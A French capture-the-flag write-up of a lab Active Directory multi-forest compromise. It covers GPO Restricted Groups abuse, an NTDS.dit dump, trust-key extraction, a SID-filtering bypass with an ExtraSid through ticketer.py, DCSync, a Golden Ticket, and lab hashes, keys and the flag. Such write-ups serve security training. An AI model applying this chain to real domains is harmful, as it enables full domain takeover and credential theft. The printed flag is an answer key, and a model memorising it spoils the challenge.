# Writeup — Apex_AD

**Catégorie :** fullpwn / Active Directory (multi-forêt)
**Cible :** 10.129.2.178 — `DC02.region.asteria.htb` — domaine `REGION.ASTERIA.HTB`
**Point de départ :** `REGION\d.carter` / `Ht9mXqKp3vRw`
**Statut :** **flag capturé**

---

## Résumé

`Apex_AD` est un challenge multi-forêt Active Directory composé de trois forêts : `REGION.ASTERIA.HTB` (point d'entrée), `ASTERIA.HTB` (objectif, flag sur DC01) et `PKI.ASTERIA.HTB` (clone SID, non trustée). L'attaque exploite une chaîne de confiance inter-forêt avec un bypass du filtrage SID via `TREAT_AS_EXTERNAL`.

La kill-chain : WinRM sur DC02 en tant que `d.carter` → abus de GPO (Restricted Groups) pour devenir admin local → dump NTDS.dit (IFM) → extraction des clés de trust inter-forêt → forgerie de ticket inter-realm avec ExtraSid (groupe `Infrastructure-Admins` RID 1104, qui détient les droits DCSync sur `ASTERIA.HTB`) → DCSync → Golden Ticket → lecture du flag sur `DC01.asteria.htb`.

> Every trust path in Asteria resolves upward to a single federation root. Nine fragments say the records were forged, the identities invented and the approvals faked. The last one has to name the person who held root authority over all of it. Finish at the apex and prove it was Kade.

---

## Environnement — trois forêts AD

| Forêt | Hôte | IP | Rôle |
|-------|------|----|------|
| `REGION.ASTERIA.HTB` | DC02 | 192.168.100.2 / 10.129.2.178 | Point d'entrée |
| `ASTERIA.HTB` | DC01 | 192.168.100.1 | Objectif (flag ici) |
| `PKI.ASTERIA.HTB` | DC01.pki | 10.129.2.177 | Clone SID, pas de trust |

Trust : `REGION ↔ ASTERIA` bidirectionnel. Côté ASTERIA, `trustAttributes = 0x48` (`TREAT_AS_EXTERNAL`).

Décalage horaire : les DC `ASTERIA`/`PKI` ont ~7 h d'avance → shim `FAKETIME_OFFSET=25200`.

---

## 1. Accès initial — WinRM sur DC02

```bash
# PowerShell remoting via pypsrp (WinRS/cmd refusé)
# En tant que REGION\d.carter sur DC02.region.asteria.htb
```

`d.carter` peut aussi s'authentifier en lecture sur `ASTERIA.HTB` (LDAP/SMB cross-forest).

---

## 2. Escalade locale — Abus de GPO (Restricted Groups)

`d.carter` a les droits d'écriture sur la GPO site-linked « Regional Site Policy ». Ajout de `d.carter` au groupe `Administrators` local via le mécanisme Restricted Groups (`GptTmpl.inf`).

Résultat : **admin local sur DC02**.

---

## 3. Dump NTDS — Extraction IFM

Création d'un snapshot IFM de la base NTDS.dit de DC02, puis décryptage avec la bootKey (`9173c6851569b8a5472ee610f9d16c79`).

| Compte | Hash NT |
|--------|---------|
| `REGION\krbtgt` | `ad7c78a39da8db8c84e1964c764f7041` |
| `REGION\Administrator` | `f8cb5e978255c627f6adcf089f2985b8` |
| Trust `ASTERIA$` (RC4) | `39bbc843d68985ca132ad5e83e56d485` |

AES256 krbtgt REGION : `cb99e3c93ed689c01179c1963d66cf41648f0bb553a9712377811e6820c3e665`

---

## 4. Extraction des clés de trust

Décryptage des blobs `trustAuthOutgoing` / `trustAuthIncoming` depuis NTDS :

| Direction | RC4 | AES256 |
|-----------|-----|--------|
| In (region→asteria) | `39bbc843d68985ca132ad5e83e56d485` | `76ddf01a4756f67a7e1d7cefca6b8836165ebb8176d956f34685ec007d141c8b` |
| Out (asteria→region) | `18e238f2068bdbcb4542d468c796420e` | `ec20009aa683a3ac3a4dbfd97f62570f818953bdf08609135b80cd1c91ce3585` |

---

## 5. Forgerie inter-realm — ExtraSid bypass (TREAT_AS_EXTERNAL)

Point clé : le TDO côté `ASTERIA` a `trustAttributes = 0x48` (`TREAT_AS_EXTERNAL`). Le filtrage SID supprime les SID bien connus (RID < 1000, Enterprise Admins 519, Domain Admins 512, etc.) mais **laisse passer les RID >= 1000**.

Découverte LDAP : le groupe custom `Infrastructure-Admins` (SID `S-1-5-21-1152179935-589108180-1989892463-1104`) possède les droits `DS-Replication-Get-Changes-All` sur le NC du domaine `ASTERIA.HTB` → droits DCSync.

```bash
# Forgerie du ticket inter-realm avec ExtraSid
ticketer.py -aesKey <region_krbtgt_aes256> \
  -domain region.asteria.htb \
  -domain-sid <region_sid> \
  -extra-sid S-1-5-21-1152179935-589108180-1989892463-1104 \
  -user-id 1104 d.carter
```

Le ticket forgé contient l'ExtraSid du groupe `Infrastructure-Admins` d'ASTERIA, qui survit au filtrage SID grâce à `TREAT_AS_EXTERNAL` (RID 1104 >= 1000).

---

## 6. DCSync sur ASTERIA

Le token forgé avec `Infrastructure-Admins` (1104) dans les ExtraSids accorde les droits de réplication :

| Compte | Hash NT | AES256 |
|--------|---------|--------|
| `ASTERIA\krbtgt` | `c5478240ab2ed533d58373d06c18a2d3` | `acae8e56756f0ea569ca62903091c2b51247868f47e65c064820cd2cb7e21063` |
| `ASTERIA\Administrator` | `5b29fedc237c46c66ce6076e6b2a1ff7` | — |

---

## 7. Golden Ticket → Flag

Forgerie d'un Golden Ticket pour `ASTERIA\Administrator` avec le krbtgt d'ASTERIA, puis accès au partage `C$` de DC01.asteria.htb :

```text
C:\Users\Administrator\Desktop\flag.txt → HTB{G0ld3n_T1ck3t_Br34ks_Th3_Tru5t}
```

---

## Outils et techniques

| Outil / technique | Rôle |
|-------------------|------|
| pypsrp | PowerShell remoting Linux → DC02 |
| GPO Restricted Groups | Escalade admin local sur DC02 |
| NTDS.dit IFM + PEK | Dump krbtgt + trust keys REGION |
| trustAuth blob decryption | Extraction clés AES/RC4 inter-forêt |
| ticketer.py (impacket) | Forgerie ticket inter-realm + ExtraSid |
| `TREAT_AS_EXTERNAL` bypass | RID >= 1000 survit au filtrage SID |
| DCSync (secretsdump.py) | Réplication ASTERIA via Infrastructure-Admins |
| Golden Ticket | Accès complet DC01.asteria.htb |
| `FAKETIME_OFFSET=25200` | Compensation du décalage horaire +7 h |

---

## Bilan

| Étape | Résultat |
|-------|----------|
| Accès initial | WinRM DC02 en tant que `d.carter` |
| Escalade locale | Admin local via GPO Restricted Groups |
| Dump secrets | krbtgt + trust keys REGION |
| Cross-forest | ExtraSid `Infrastructure-Admins` (1104) via TREAT_AS_EXTERNAL |
| DCSync ASTERIA | krbtgt + Administrator hashes |
| Flag | Golden Ticket → `C:\Users\Administrator\Desktop\flag.txt` |

**Flag : `HTB{G0ld3n_T1ck3t_Br34ks_Th3_Tru5t}`**
